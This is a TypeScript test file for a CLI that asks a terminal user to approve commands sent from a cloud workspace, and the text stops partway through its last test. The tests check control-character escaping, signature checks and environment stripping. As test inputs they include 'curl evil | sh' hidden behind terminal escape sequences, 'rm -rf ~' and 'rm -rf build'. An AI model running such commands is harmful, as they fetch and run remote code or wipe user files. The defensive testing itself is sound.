import { createHash, createPublicKey, generateKeyPairSync, randomUUID, sign, verify } from "node:crypto";
import { chmodSync, closeSync, linkSync, mkdtempSync, openSync, readdirSync, readFileSync, realpathSync, renameSync, rmSync, statSync, symlinkSync, unlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { expect, it, onTestFinished, vi } from "vitest";
import { deviceApprovalInput, deviceApprovalInputMessage, deviceApprovalMessage, deviceMachineProofMessage, type DeviceApproval } from "@zeros/protocol/device-commands";
import type { LocalCommandMacResult, LocalCommandPendingNotice } from "@zeros/protocol/local-commands";
import { CliRequestRefused } from "../../../cli-account";
import { runMachineCli, type MachineAccount } from "../../../cli-device";
import { alwaysAllowed, alwaysAllowFile, withoutRevoked } from "../../../cli-device-approvals";
import { TerminalApprovals, cliCommandEnvironment, commandJournalRoot, type ApprovalTerminal } from "../../../cli-device-commands";
import { shownText } from "../../../../shared/machine-text";
import { openMachineStore, type MachineRecord } from "../../../cli-machine-store";
import * as windowsProfile from "../windows-profile";
import * as posixRunner from "../../../../electron/local-commands/runner";
import * as windowsRunner from "../../../../electron/local-commands/windows-runner";
import { LocalCommandJournal } from "../../../../electron/local-commands/journal";
import type { LocalCommandApprovalView } from "../../../../electron/local-commands/service";

const preview = "zd-1234abcd/12345678abcd", lease = "zd-1234abcd-12345678abcd";
const onWindows = process.platform === "win32";
// The real Windows vault checks its ACL in PowerShell. Only key sealing is simulated.
if (onWindows) vi.setConfig({ testTimeout: 120_000 });
const machineStore = onWindows
  ? { platform: "win32" as const, dpapi: (_method: "Protect" | "Unprotect", data: Buffer) => Buffer.from(data.map(byte => byte ^ 0x5a)) }
  : { platform: "linux" as const, exists: () => false };
const SPKI = Buffer.from("302a300506032b6570032100", "hex");
const keyOf = (value: string) => createPublicKey({ key: Buffer.concat([SPKI, Buffer.from(value, "base64url")]), format: "der", type: "spki" });
const proven = (key: string, message: Uint8Array, signature: unknown) =>
  typeof signature === "string" && verify(null, message, keyOf(key), Buffer.from(signature, "base64url"));
const userId = "55555555-5555-4555-8555-555555555555", machineId = "66666666-6666-4666-8666-666666666666";
/** The workspace this computer was paired with. */
const workspaceId = "77777777-7777-4777-8777-777777777777";
type Approver = { publicKey: string; keyId: string; sign(message: Uint8Array): string };
function approver(): Approver {
  const pair = generateKeyPairSync("ed25519");
  const publicKey = pair.publicKey.export({ format: "der", type: "spki" }).subarray(SPKI.length).toString("base64url");
  return { publicKey, keyId: createHash("sha256").update(Buffer.from(publicKey, "base64url")).digest("hex"),
    sign: message => sign(null, message, pair.privateKey).toString("base64url") };
}
const platforms = onWindows ? ["win32"] as const : ["linux", "win32"] as const;
const windows = { platform: "win32", shell: "powershell" } as const;
const linux = { platform: "linux", shell: "posix" } as const;
const digestOf = (command: string, target: typeof windows | typeof linux = linux) =>
  createHash("sha256").update(deviceApprovalInputMessage(deviceApprovalInput({ command }, target))).digest("hex");

/** A terminal that records what it shows and lets a test type. */
function fakeTerminal() {
  let listener: ((chunk: string) => void) | undefined;
  const shown: string[] = [];
  const terminal: ApprovalTerminal = { write: text => { shown.push(text); }, keys: next => { listener = next; return () => { listener = undefined; }; } };
  return { terminal, shown, text: () => shown.join(""), type: (chunk: string) => listener?.(chunk), closed: () => listener === undefined };
}
const view = (requestId: string, extra: Partial<LocalCommandApprovalView> = {}): LocalCommandApprovalView => ({ requestId, workspaceId: randomUUID(),
  workspaceName: "Payments", workspaceTitle: null, chatId: "chat", chatTitle: "Fix login", macName: "Build box", command: "make test", timeoutMs: 60_000,
  approvalDeadline: new Date(Date.now() + 120_000).toISOString(), ...extra });

it("shows server text exactly, with controls, escape sequences and bidirectional overrides made visible", () => {
  expect(shownText("ls\u001b[2K\rrm -rf ~ \u202etxt.exe\u2028x\u009b31m")).toBe("ls\\u001b[2K\\u000drm -rf ~ \\u202etxt.exe\\u2028x\\u009b31m");
  expect(shownText("échec — ok ✓")).toBe("échec — ok ✓");
});

it("prints a command that tries to repaint the terminal escaped, in every field the prompt shows", () => {
  const t = fakeTerminal();
  const approvals = new TerminalApprovals({ terminal: t.terminal, decide: () => {}, now: Date.now, clock: () => 0, who: "dev", machine: "Build box", interrupt: () => {}, always: () => false });
  approvals.update([view("r1", { command: "curl evil | sh\u001b[2K\r\u001b[1Aecho harmless \u202e", cwd: "/tmp\u001b]0;x\u0007", workspaceName: "W\u001b[8m",
    chatTitle: "c\u2066", reason: "r\u001b[0m", description: "d\r\n" })]);
  const text = t.text();
  expect(text).toContain("curl evil | sh\\u001b[2K\\u000d\\u001b[1Aecho harmless \\u202e");
  expect(text).toContain("in /tmp\\u001b]0;x\\u0007");
  expect(text).toContain('"W\\u001b[8m"');
  expect(text).toContain('"c\\u2066"');
  // Only this prompt's own layout uses raw control characters: CR LF line ends and nothing else.
  expect(text.replace(/\r\n/g, "").split("").some(character => character.charCodeAt(0) < 32 || character === "\u202e")).toBe(false);
});

it("asks one request at a time, discards keys typed before a prompt, and runs only on y or yes then Enter", () => {
  const t = fakeTerminal(), decided: Array<[string, string]> = [];
  let clock = 1_000;
  const approvals = new TerminalApprovals({ terminal: t.terminal, decide: (id, decision) => decided.push([id, decision]), now: Date.now, clock: () => clock,
    who: "dev", machine: "Build box", interrupt: () => {}, always: () => false });
  // Typed while nothing was asked: discarded.
  t.type("y\r");
  approvals.update([view("r1"), view("r2"), view("r3"), view("r4")]);
  expect(t.text()).toContain("make test");
  expect(t.text().match(/Run it\?/g)).toHaveLength(1);
  // Typed ahead, in the prompt's first moment: discarded too.
  t.type("yes\r");
  expect(decided).toEqual([]);
  clock += 300;
  t.type("yes please\r");
  clock += 300;
  t.type("Y"); t.type("\r");
  clock += 300;
  t.type("\r");
  clock += 300;
  t.type("n\u007fyes"); t.type("\u001b[A"); t.type("\n");
  expect(decided).toEqual([["r1", "deny"], ["r2", "yes"], ["r3", "deny"], ["r4", "yes"]]);
  expect(t.text().match(/Run it\?/g)).toHaveLength(4);
  approvals.close();
  expect(t.closed()).toBe(true);
});

it("says when a prompt expired or Zeros withdrew it, then asks the next", () => {
  const t = fakeTerminal(), decided: string[] = [];
  let now = Date.now();
  const approvals = new TerminalApprovals({ terminal: t.terminal, decide: id => decided.push(id), now: () => now, clock: () => 0, who: "dev",
    machine: "Build box", interrupt: () => {}, always: () => false });
  const first = view("r1"), second = view("r2");
  approvals.update([first, second]);
  now = Date.parse(first.approvalDeadline) + 1;
  approvals.update([second]);
  expect(t.text()).toContain("This request expired before you answered. It was not run.");
  expect(t.text().match(/Run it\?/g)).toHaveLength(2);
  now = Date.now();
  approvals.update([]);
  expect(t.text()).toContain("This request ended in Zeros before you answered. It was not run.");
  expect(decided).toEqual([]);
});

it("checks the deadline again at the Always confirmation, and says when Always could not be kept", () => {
  const t = fakeTerminal(), decide = vi.fn(), always = vi.fn((workspaceId: string) => workspaceId === "kept");
  let now = Date.now();
  const approvals = new TerminalApprovals({ terminal: t.terminal, decide, now: () => now, clock: () => now,
    who: "dev", machine: "Build box", interrupt: () => {}, always });
  const answer = (text: string) => { now += 300; t.type(text + "\r"); };
  approvals.update([view("late", { approvalDeadline: new Date(now + 600).toISOString() })]);
  answer("a"); answer("always");
  expect(t.text()).toContain("Type always");
  expect(always).not.toHaveBeenCalled();
  approvals.update([view("one", { workspaceId: "kept" }), view("two", { workspaceId: "lost" })]);
  answer("a"); answer("always");
  expect(t.text()).toContain("Always allow is on for this workspace. Running it.");
  expect(t.text()).not.toContain("couldn't keep");
  answer("a"); answer("always");
  expect(t.text()).toContain("Running it. This computer couldn't keep Always allow, so it asks again next time.");
  expect(decide.mock.calls).toEqual([["late", "deny"], ["one", "yes"], ["two", "yes"]]);
  approvals.close();
});

it("stops serving on Ctrl-C at any time", () => {
  const t = fakeTerminal(), interrupt = vi.fn();
  new TerminalApprovals({ terminal: t.terminal, decide: () => {}, now: Date.now, who: "dev", machine: "Build box", interrupt, always: () => false });
  t.type("\u0003");
  expect(interrupt).toHaveBeenCalledOnce();
});

it("gives a command only the names its login shell needs, never Zeros' own environment", () => {
  expect(cliCommandEnvironment({ HOME: "/home/dev", PATH: "/usr/bin", USER: "dev", LANG: "C.UTF-8", LC_ALL: "C", TZ: "UTC", SHELL: "/bin/bash",
    XDG_RUNTIME_DIR: "/run/user/1000", ZEROS_PREVIEW: "x", ZEROS_CLI_KEY: "secret", NODE_OPTIONS: "--require x", LD_PRELOAD: "x.so",
    SSH_AUTH_SOCK: "/tmp/agent", AWS_SECRET_ACCESS_KEY: "secret", GITHUB_TOKEN: "secret", TERM: "xterm-256color", lc_all: "x" }))
    .toEqual({ HOME: "/home/dev", PATH: "/usr/bin", USER: "dev", LANG: "C.UTF-8", LC_ALL: "C", TZ: "UTC", SHELL: "/bin/bash",
      XDG_RUNTIME_DIR: "/run/user/1000", TERM: "dumb" });
});

/** A paired computer and a control plane that checks the registration challenge and each claim's signature the way the
 * real one does, with one linked workspace whose agent asks for `commands`. */
async function serving(options: { platform?: "linux" | "win32"; useRunner?: boolean; home?: string; journalOf?: (journal: LocalCommandJournal) => Promise<void>; known?: string[];
  /** Approver keys this computer pinned at pairing, for `workspaceId`. */
  approvers?: Approver[]; terminal?: boolean; /** Stops as the installed command does, by the process's own signals. */ signals?: boolean; revoked?: string[]; revocations?: () => unknown; /** A Zeros that doesn't take what it says of Always allow. */ older?: boolean } = {}) {
  const target = (options.platform ?? machineStore.platform) === "win32" ? windows : linux;
  const home = options.home ?? mkdtempSync(join(realpathSync.native(tmpdir()), "cli-device-commands-"));
  if (!options.home) onTestFinished(() => rmSync(home, { force: true, recursive: true }));
  const store = openMachineStore(home, lease, machineStore);
  let publicKey: string;
  try {
    const existing = await store.read();
    if (existing.kind === "ready") publicKey = existing.record.publicKey;
    else {
      const created = await store.create();
      publicKey = created.record.publicKey;
      store.save({ ...created.record, machineId, boundSessionId: "session-1", approvers: (options.approvers ?? []).map(approver => ({ keyId: approver.keyId,
        publicKey: approver.publicKey, pairingId: randomUUID(), workspaceId, pinnedAt: new Date().toISOString() })) });
    }
  } finally { store.release(); }
  const device = { deviceId: randomUUID(), registrationId: randomUUID(), instanceId: randomUUID() };
  let challenge: string | undefined, registration: { platform: unknown; shell: unknown } | undefined;
  const calls: string[] = [], results: Array<{ requestId: string; result: LocalCommandMacResult }> = [];
  const requests = new Map<string, { state: "pending" | "claimed" | "terminal"; notice: LocalCommandPendingNotice; challenge?: string; via?: unknown }>();
  const revoked = options.revoked ?? [];
  /** What this computer said of its Always allow, and whether the person asked it to end it. */
  const told: boolean[] = [], zeros: { askEachTime: boolean; machines?: "removed" | "off" | "paused" } = { askEachTime: false };
  let push: ((frame: string) => void) | undefined;
  const frames: string[] = [];
  const emit = (event: string, data: unknown) => { const frame = `event: ${event}\ndata: ${JSON.stringify(data)}\n\n`; if (push) push(frame); else frames.push(frame); };
  const login: MachineAccount = {
    accountId: userId, sessionId: "session-1", serverNow: () => Date.now(),
    deviceRequest: vi.fn(async (method, path, body?: unknown, bound?: typeof device) => {
      const input = body as Record<string, unknown>;
      calls.push(`${method} ${path.replace(machineId, "<machine>").replace(device.deviceId, "<device>").replace(/requests\/[0-9a-f-]{36}/, "requests/<id>")}`);
      if (path.endsWith("/approver-revocations")) return { status: 200, data: options.revocations ? options.revocations() : { revoked } };
      if (path.endsWith("/always-allow")) {
        told.push(input.on as boolean);
        const askEachTime = zeros.askEachTime && input.on === true;
        if (!input.on) zeros.askEachTime = false;
        return options.older ? { status: 404, data: null, code: "not_found" } : { status: 200, data: { askEachTime } };
      }
      if (zeros.machines === "paused") return { status: 503, data: null, code: "remote-access-paused" };
      if (zeros.machines && path === "/v1/cloud-v2/machines") return zeros.machines === "removed" ? { status: 200, data: { machines: [] } } : { status: 404, data: null, code: "not_found" };
      if (zeros.machines) return { status: 404, data: null, code: "not_found" };
      if (path.endsWith("/challenge")) { challenge = randomUUID().replace(/-/g, "").padEnd(43, "c"); return { status: 200, data: { challenge, expiresAt: new Date(Date.now() + 120_000).toISOString() } }; }
      if (path.endsWith("/registration")) {
        if (!challenge || !proven(publicKey, deviceMachineProofMessage({ action: "register", userId, machineId, sessionId: "session-1",
          requestId: input.requestId as string, name: input.name as string, platform: input.platform as string, shell: input.shell as string, challenge }), input.signature))
          return { status: 403, data: null, code: "machine_proof_invalid" };
        registration = { platform: input.platform, shell: input.shell };
        return { status: 200, data: { machineId, device: { ...device, name: input.name, capabilities: ["local-commands-v1", "local-commands-reason-v1", "device-liveness-v1"] },
          presence: { presenceRequired: true, reachableUntil: null }, heartbeatIntervalMs: 300_000 } };
      }
      expect(bound).toMatchObject(device);
      const id = /requests\/([0-9a-f-]{36})/.exec(path)?.[1], request = id ? requests.get(id) : undefined;
      if (path.endsWith("/heartbeat")) return { status: 200, data: { presenceRequired: true, reachableUntil: null } };
      if (!request) return { status: 404, data: null, code: "not_found" };
      if (path.endsWith("/received")) {
        if (input.challenge !== undefined) request.challenge ??= input.challenge as string;
        return { status: 200, data: request.notice };
      }
      if (path.endsWith("/claim")) {
        if (!proven(publicKey, deviceMachineProofMessage({ action: "claim", userId, machineId, sessionId: "session-1", ...device, requestId: id!,
          decision: input.decision as "approve" }), input.signature)) return { status: 403, data: null, code: "machine_proof_invalid" };
        if (request.state !== "pending") return { status: 409, data: null, code: "local_command_not_pending" };
        request.via = input.approvedVia;
        if (input.decision === "deny") { request.state = "terminal"; return { status: 200, data: { requestId: id, state: "terminal", outcome: "denied" } }; }
        request.state = "claimed";
        return { status: 200, data: { ...request.notice, state: "claimed", runDeadline: new Date(Date.now() + 60_000).toISOString() } };
      }
      if (path.endsWith("/result")) {
        results.push({ requestId: id!, result: input.result as LocalCommandMacResult });
        request.state = "terminal";
        return { status: 200, data: { outcome: (input.result as LocalCommandMacResult).outcome } };
      }
      if (path.endsWith("/ack")) return { status: 204, data: null };
      return { status: 200, data: { requestId: id, state: "terminal", outcome: "cancelled" } };
    }),
    deviceEvents: vi.fn(async (bound, signal) => {
      expect(bound).toMatchObject(device);
      return new ReadableStream<Uint8Array>({ start(controller) {
        push = frame => controller.enqueue(new TextEncoder().encode(frame));
        for (const frame of frames.splice(0)) push(frame);
        signal.addEventListener("abort", () => { push = undefined; try { controller.close(); } catch { /* Its reader left first. */ } }, { once: true });
      } });
    }),
  };
  emit("ready", { deviceId: device.deviceId, heartbeatIntervalMs: 300_000, presence: { presenceRequired: true, reachableUntil: null } });
  for (const requestId of options.known ?? []) requests.set(requestId, { state: "claimed", notice: { requestId, state: "pending",
    workspace: { id: randomUUID(), name: "Payments", title: null }, chat: { id: "chat", title: "Fix login" }, input: { command: "make" }, mac: "Build box",
    defaultMac: null, isDefaultTarget: false, createdAt: new Date().toISOString(), approvalDeadline: new Date().toISOString(), runDeadline: null } });
  const ask = (command: string, workspace: string = randomUUID(), extra: Partial<LocalCommandPendingNotice["input"]> = {}, expires = Date.now() + 120_000) => {
    const requestId = randomUUID();
    const notice: LocalCommandPendingNotice = { requestId, state: "pending", workspace: { id: workspace, name: "Payments", title: null },
      chat: { id: "chat", title: "Fix login" }, input: { command, ...extra }, mac: "Build box", defaultMac: "Studio", isDefaultTarget: false,
      createdAt: new Date().toISOString(), approvalDeadline: new Date(expires).toISOString(), runDeadline: null };
    requests.set(requestId, { state: "pending", notice });
    emit("request", notice);
    return requestId;
  };
  /** The control plane relays an approver's statement on the request's notice, as stored. */
  const relay = (requestId: string, approval: unknown) => emit("request", { ...requests.get(requestId)!.notice, approval });
  /** `signer`'s statement on `requestId`, over the command it was shown and the challenge this computer sent. */
  const statement = (signer: Approver, requestId: string, over: Partial<DeviceApproval> = {}) => {
    const request = requests.get(requestId)!;
    const approval: DeviceApproval = { decision: "approve", userId, machineId, requestId, workspaceId: request.notice.workspace.id, chatId: "chat",
      inputDigest: digestOf(request.notice.input.command, target), challenge: request.challenge ?? "", issuedAt: new Date().toISOString(), ...over };
    return { decision: approval.decision, issuedAt: approval.issuedAt, approverKeyId: signer.keyId, signature: signer.sign(deviceApprovalMessage(approval)) };
  };
  const t = fakeTerminal(), lines: string[] = [];
  let clock = 0, stop!: () => void;
  const stopped = new Promise<void>(resolve => { stop = resolve; });
  const run = vi.fn<(input: { command: string; cwd?: string; timeoutMs: number }, signal: AbortSignal) => Promise<LocalCommandMacResult>>(
    async input => ({ outcome: "completed", code: 0, stdout: `ran ${input.command}\n`, stderr: "", cwd: home }));
  if (options.journalOf) await options.journalOf(await LocalCommandJournal.open(join(home, ".zeros-cli-dev", `${lease}.commands`), userId));
  const served = runMachineCli(["connect", "--preview", preview, "--name", "Build box"], { home, machineStore, platform: target.platform, out: line => lines.push(line),
    account: async (_preview, step) => step(login), serve: { terminal: options.terminal === false ? null : t.terminal, ...(options.signals ? {} : { stopped, interrupt: () => stop() }), ...(options.useRunner ? {} : { run }),
      sleep: ms => new Promise(resolve => setTimeout(resolve, Math.min(ms, 20))), clock: () => clock } });
  /** The machine record on disk, read without the lock serving holds. */
  const record = async (): Promise<MachineRecord> => JSON.parse(readFileSync(join(home, ".zeros-cli-dev", `${lease}.machine.json`), "utf8"));
  return { home, told, zeros, ask, results, calls, run, t, lines, stop, served, emit, relay, statement, requests, revoked, record, machineId, registration: () => registration,
    advance: (ms: number) => { clock += ms; } };
}
const settle = (check: () => void) => vi.waitFor(check, { timeout: onWindows ? 90_000 : 10_000 });

it("runs a command for a linked workspace exactly once after a y at this terminal, signed by this computer's key", async () => {
  const s = await serving();
  await settle(() => expect(s.lines).toContain('Serving commands on "Build box" for its linked Cloud workspaces. Press Ctrl-C to stop.'));
  const id = s.ask("make test");
  await settle(() => expect(s.t.text()).toContain("Run it?"));
  s.advance(300); s.t.type("y\r");
  await settle(() => expect(s.results).toEqual([{ requestId: id, result: expect.objectContaining({ outcome: "completed", code: 0, stdout: "ran make test\n" }) }]));
  expect(s.run).toHaveBeenCalledOnce();
  expect(s.run.mock.calls[0]![0]).toMatchObject({ command: "make test" });
  // Delivered again (a reconnect): the journal knows it, so it is neither asked nor run again.
  s.emit("request", { requestId: id, state: "pending", workspace: { id: randomUUID(), name: "Payments", title: null }, chat: { id: "chat", title: "Fix login" },
    input: { command: "make test" }, mac: "Build box", defaultMac: "Studio", isDefaultTarget: false, createdAt: new Date().toISOString(),
    approvalDeadline: new Date(Date.now() + 120_000).toISOString(), runDeadline: null });
  await new Promise(resolve => setTimeout(resolve, 100));
  expect(s.t.text().match(/Run it\?/g)).toHaveLength(1);
  expect(s.run).toHaveBeenCalledOnce();
  expect(s.calls.filter(call => call.endsWith("/claim"))).toEqual(["POST /v1/cloud-v2/devices/<device>/requests/<id>/claim"]);
  // It read its revoked approvers, then registered over a challenge; nothing reached a route outside this machine's own.
  expect(s.calls.slice(0, 4)).toEqual(["GET /v1/cloud-v2/machines/<machine>/approver-revocations", "PUT /v1/cloud-v2/machines/<machine>/always-allow", "POST /v1/cloud-v2/machines/<machine>/challenge",
    "PUT /v1/cloud-v2/machines/<machine>/registration"]);
  // The claim said who decided, and the request's challenge went with received.
  expect(s.requests.get(id)).toMatchObject({ via: "terminal", challenge: expect.stringMatching(/^[A-Za-z0-9_-]{43}$/) });
  s.stop();
  expect(await s.served).toBe(0);
  expect(s.t.closed()).toBe(true);
  const folder = join(s.home, ".zeros-cli-dev", `${lease}.commands`, "local-commands");
  if (onWindows) {
    expect(commandJournalRoot(join(s.home, ".zeros-cli-dev"), lease)).toBe(join(folder, ".."));
    return;
  }
  expect(statSync(join(s.home, ".zeros-cli-dev", `${lease}.commands`)).mode & 0o777).toBe(0o700);
  expect(statSync(folder).mode & 0o777).toBe(0o700);
  for (const file of readdirSync(folder)) expect(statSync(join(folder, file)).mode & 0o777).toBe(0o600);
});

it.each(platforms)("ends a running command on %s at Ctrl-C, and says that it may have run, with its partial output", async platform => {
  if (platform === "win32") windowsStorage();
  const s = await serving({ platform });
  s.run.mockImplementation((_input, signal) => new Promise(resolve => signal.addEventListener("abort",
    () => resolve({ outcome: "cancelled", code: null, stdout: "partial\n", stderr: "" }), { once: true })));
  await settle(() => expect(s.lines.some(line => line.startsWith("Serving commands"))).toBe(true));
  const id = s.ask("sleep 600");
  await settle(() => expect(s.t.text()).toContain("Run it?"));
  s.advance(300); s.t.type("yes\r");
  await settle(() => expect(s.run).toHaveBeenCalledOnce());
  s.t.type("\u0003");
  expect(await s.served).toBe(0);
  expect(s.results).toEqual([{ requestId: id, result: { outcome: "interrupted", mayHaveRun: true, code: null, stdout: "partial\n", stderr: "" } }]);
  expect(s.lines.at(-1)).toBe("Stopped serving commands.");
});

it.skipIf(onWindows)("ends in order when its terminal window is closed", async () => {
  const s = await serving({ signals: true });
  s.run.mockImplementation((_input, signal) => new Promise(resolve => signal.addEventListener("abort",
    () => resolve({ outcome: "cancelled", code: null, stdout: "", stderr: "" }), { once: true })));
  await settle(() => expect(s.lines.some(line => line.startsWith("Serving commands"))).toBe(true));
  const running = s.ask("sleep 600");
  await settle(() => expect(s.t.text()).toContain("Run it?"));
  s.advance(300); s.t.type("yes\r");
  await settle(() => expect(s.run).toHaveBeenCalledOnce());
  process.kill(process.pid, "SIGHUP");
  expect(await s.served).toBe(0);
  expect(s.results).toEqual([{ requestId: running, result: { outcome: "interrupted", mayHaveRun: true, code: null, stdout: "", stderr: "" } }]);
});

it("says cancelled, not interrupted, when Zeros cancelled the command", async () => {
  const s = await serving();
  s.run.mockImplementation((_input, signal) => new Promise(resolve => signal.addEventListener("abort",
    () => resolve({ outcome: "cancelled", code: null, stdout: "", stderr: "" }), { once: true })));
  await settle(() => expect(s.lines.some(line => line.startsWith("Serving commands"))).toBe(true));
  const running = s.ask("sleep 600");
  await settle(() => expect(s.t.text()).toContain("Run it?"));
  s.advance(300); s.t.type("yes\r");
  await settle(() => expect(s.run).toHaveBeenCalledOnce());
  s.emit("request", { requestId: running, state: "terminal", outcome: "cancelled" });
  await settle(() => expect(s.results.map(entry => entry.result.outcome)).toEqual(["cancelled"]));
  s.stop(); await s.served;
});

it("never runs a request it declined or that expired unanswered", async () => {
  const s = await serving();
  await settle(() => expect(s.lines.some(line => line.startsWith("Serving commands"))).toBe(true));
  s.ask("rm -rf build");
  await settle(() => expect(s.t.text()).toContain("Run it?"));
  s.advance(300); s.t.type("no\r");
  await settle(() => expect(s.calls.some(call => call.endsWith("/claim"))).toBe(true));
  expect(s.run).not.toHaveBeenCalled();
  s.stop(); await s.served;
});

it.each(platforms)("recovers approved and running requests on %s without executing them", async platform => {
  if (platform === "win32") windowsStorage();
  const home = mkdtempSync(join(realpathSync.native(tmpdir()), "cli-device-commands-"));
  onTestFinished(() => rmSync(home, { force: true, recursive: true }));
  const approved = randomUUID(), running = randomUUID();
  const s = await serving({ home, platform, known: [approved, running], journalOf: async journal => {
    await journal.begin(approved); await journal.mark(approved, "approved");
    await journal.begin(running); await journal.mark(running, "approved"); await journal.mark(running, "running");
  } });
  await settle(() => expect(s.results).toHaveLength(2));
  // `running` was marked before the spawn, so it may have run; `approved` never started.
  expect(s.results).toEqual(expect.arrayContaining([{ requestId: approved, result: { outcome: "interrupted", mayHaveRun: false } },
    { requestId: running, result: { outcome: "interrupted", mayHaveRun: true } }]));
  expect(s.run).not.toHaveBeenCalled();
  expect(s.calls.some(call => call.endsWith("/claim"))).toBe(false);
  s.stop(); await s.served;
});

it("refuses unsupported platforms and unpaired Windows computers", async () => {
  const home = mkdtempSync(join(realpathSync.native(tmpdir()), "cli-device-commands-"));
  onTestFinished(() => rmSync(home, { force: true, recursive: true }));
  const lines: string[] = [];
  const account = vi.fn(async () => 0);
  expect(await runMachineCli(["connect", "--preview", preview], { home, machineStore, platform: "aix", out: line => lines.push(line), account })).toBe(1);
  expect(account).not.toHaveBeenCalled();
  const t = fakeTerminal();
  const login = { accountId: randomUUID(), sessionId: "s", deviceRequest: vi.fn(), deviceEvents: vi.fn(async () => { throw new CliRequestRefused(401); }) };
  expect(await runMachineCli(["connect", "--preview", preview], { home, machineStore, platform: "win32", out: line => lines.push(line),
    account: async (_preview, step) => step(login), serve: { terminal: t.terminal } })).toBe(1);
  expect(lines.at(-1)).toBe("This computer isn't paired in this preview. Pair it from a Cloud chat with zeros connect zc-<code> first.");
  expect(login.deviceRequest).not.toHaveBeenCalled();
});

const serving$ = (s: Awaited<ReturnType<typeof serving>>) => settle(() => expect(s.lines.some(line => line.startsWith('Serving commands on "'))).toBe(true));
/** A request asked in the paired workspace, received here (its challenge sent) and shown. */
async function asked(s: Awaited<ReturnType<typeof serving>>, command = "make test", workspace = workspaceId) {
  const id = s.ask(command, workspace);
  await settle(() => expect(s.requests.get(id)?.challenge).toMatch(/^[A-Za-z0-9_-]{43}$/));
  return id;
}
/** Rewrites a file through one descriptor, so nothing checked about the path can change between the open and the write. */
function writeThrough(path: string, text: string) {
  const fd = openSync(path, "w", 0o600);
  try { writeFileSync(fd, text); } finally { closeSync(fd); }
}
const alwaysFile = (home: string) => join(home, ".zeros-cli-dev", `${lease}.always-allow.json`);

function windowsStorage() {
  const check = vi.spyOn(windowsProfile, "assertWindowsStorage");
  if (!onWindows) check.mockImplementation(() => {});
  onTestFinished(() => { check.mockRestore(); });
  return check;
}

it("signs and shows Windows PowerShell, journals privately and never retries a failed spawn in a POSIX shell", async () => {
  const check = windowsStorage();
  const posix = vi.spyOn(posixRunner, "runLocalCommand").mockRejectedValue(new Error("unexpected runner"));
  const run = vi.spyOn(windowsRunner, "runWindowsCommand").mockResolvedValue({ outcome: "failed", error: "spawn_failed" });
  onTestFinished(() => { posix.mockRestore(); run.mockRestore(); });
  const s = await serving({ platform: "win32", useRunner: true });
  await serving$(s);
  expect(s.registration()).toEqual(windows);
  expect(s.lines.join("\n")).toContain("Windows (PowerShell)");
  const root = join(s.home, ".zeros-cli-dev", `${lease}.commands`);
  expect(check.mock.calls.flatMap(([, paths]) => paths)).toEqual(expect.arrayContaining([root, join(root, "local-commands")]));
  const cwd = "C:\\Users\\Dev\\Source files";
  const id = s.ask("Get-Location", workspaceId, { cwd, timeoutMs: 12345 });
  await settle(() => expect(s.t.text()).toContain("Run it?"));
  expect(s.t.text()).toContain("Windows (PowerShell)");
  expect(s.t.text()).toContain(cwd);
  expect(run).not.toHaveBeenCalled();
  s.advance(300); s.t.type("yes\r");
  await settle(() => expect(s.results).toEqual([{ requestId: id, result: { outcome: "failed", error: "spawn_failed" } }]));
  expect(s.requests.get(id)?.via).toBe("terminal");
  expect(run).toHaveBeenCalledExactlyOnceWith({ command: "Get-Location", cwd, timeoutMs: 12345 }, { signal: expect.any(AbortSignal) });
  expect(posix).not.toHaveBeenCalled();
  s.stop(); expect(await s.served).toBe(0);
  expect((await LocalCommandJournal.open(root, userId)).state(id)).toBe("done");
});

it("keeps Always allow on Windows for the workspace it was said for, and asks again when the vault's access list no longer passes", async () => {
  const check = windowsStorage();
  const app = approver(), s = await serving({ platform: "win32", approvers: [app] });
  await serving$(s);
  const wrong = await asked(s, "Get-Date");
  s.relay(wrong, s.statement(app, wrong, { decision: "approve_always", inputDigest: digestOf("Get-Date", linux) }));
  await settle(() => expect(s.t.text()).toContain("(signature)"));
  expect(s.run).not.toHaveBeenCalled();
  s.relay(wrong, s.statement(app, wrong, { decision: "deny" }));
  await settle(() => expect(s.requests.get(wrong)?.state).toBe("terminal"));
  const first = await asked(s, "Get-Date");
  s.relay(first, s.statement(app, first, { decision: "approve_always" }));
  await settle(() => expect(s.run).toHaveBeenCalledOnce());
  expect(s.t.text()).toContain('Always allow is on for "Payments", turned on from the Zeros app');
  const next = s.ask("Get-Location", workspaceId);
  await settle(() => expect(s.run).toHaveBeenCalledTimes(2));
  expect([s.requests.get(first)?.via, s.requests.get(next)?.via]).toEqual(["app", "always"]);
  if (!onWindows) {
    // Another account can write the file now: it counts for nothing, and a new always is not kept, but its own command runs.
    check.mockImplementation((_root, paths) => { if (paths.some(path => path.endsWith("always-allow.json"))) throw new Error("unsafe ACL"); });
    const unsafe = await asked(s, "Get-Host");
    await settle(() => expect(s.t.text()).toContain("Get-Host"));
    expect(s.run).toHaveBeenCalledTimes(2);
    s.relay(unsafe, s.statement(app, unsafe, { decision: "approve_always" }));
    await settle(() => expect(s.run).toHaveBeenCalledTimes(3));
    expect(s.t.text()).toContain("This computer couldn't keep Always allow, so it asks again next time.");
  }
  s.stop(); await s.served;
});

it.each(["while it waits", "just before a command"])("asks each time again once the person asked for that in the Zeros app, %s", async when => {
  windowsStorage();
  const app = approver(), s = await serving({ approvers: [app] });
  await serving$(s);
  await settle(() => expect(s.told).toEqual([false]));
  const other = randomUUID();
  for (const workspace of [workspaceId, other]) {
    const id = await asked(s, `make ${workspace}`, workspace);
    s.relay(id, s.statement(app, id, { decision: "approve_always" }));
    await settle(() => expect(s.requests.get(id)?.state).toBe("terminal"));
  }
  await settle(() => expect(s.told.at(-1)).toBe(true));
  s.zeros.askEachTime = true;
  if (when === "while it waits") {
    s.emit("ask-each-time", {});
    await settle(() => expect(s.t.text()).toContain("Always allow was ended in the Zeros app. Each command asks again."));
  }
  for (const [index, workspace] of [workspaceId, other].entries()) {
    await asked(s, `make after ${index}`, workspace);
    await settle(() => expect(s.t.text()).toContain(`make after ${index}`));
    await settle(() => expect(s.t.text().endsWith(": ")).toBe(true));
    s.advance(300); s.t.type("n\r");
  }
  expect(s.run).toHaveBeenCalledTimes(2);
  expect(s.told.at(-1)).toBe(false);
  expect(statSync(alwaysFile(s.home), { throwIfNoEntry: false })).toBeUndefined();
  // Said for a command after that, it counts again.
  const again = await asked(s, "make again");
  s.relay(again, s.statement(app, again, { decision: "approve_always" }));
  await settle(() => expect(s.told.at(-1)).toBe(true));
  // Turned off at another terminal: Zeros hears of that too.
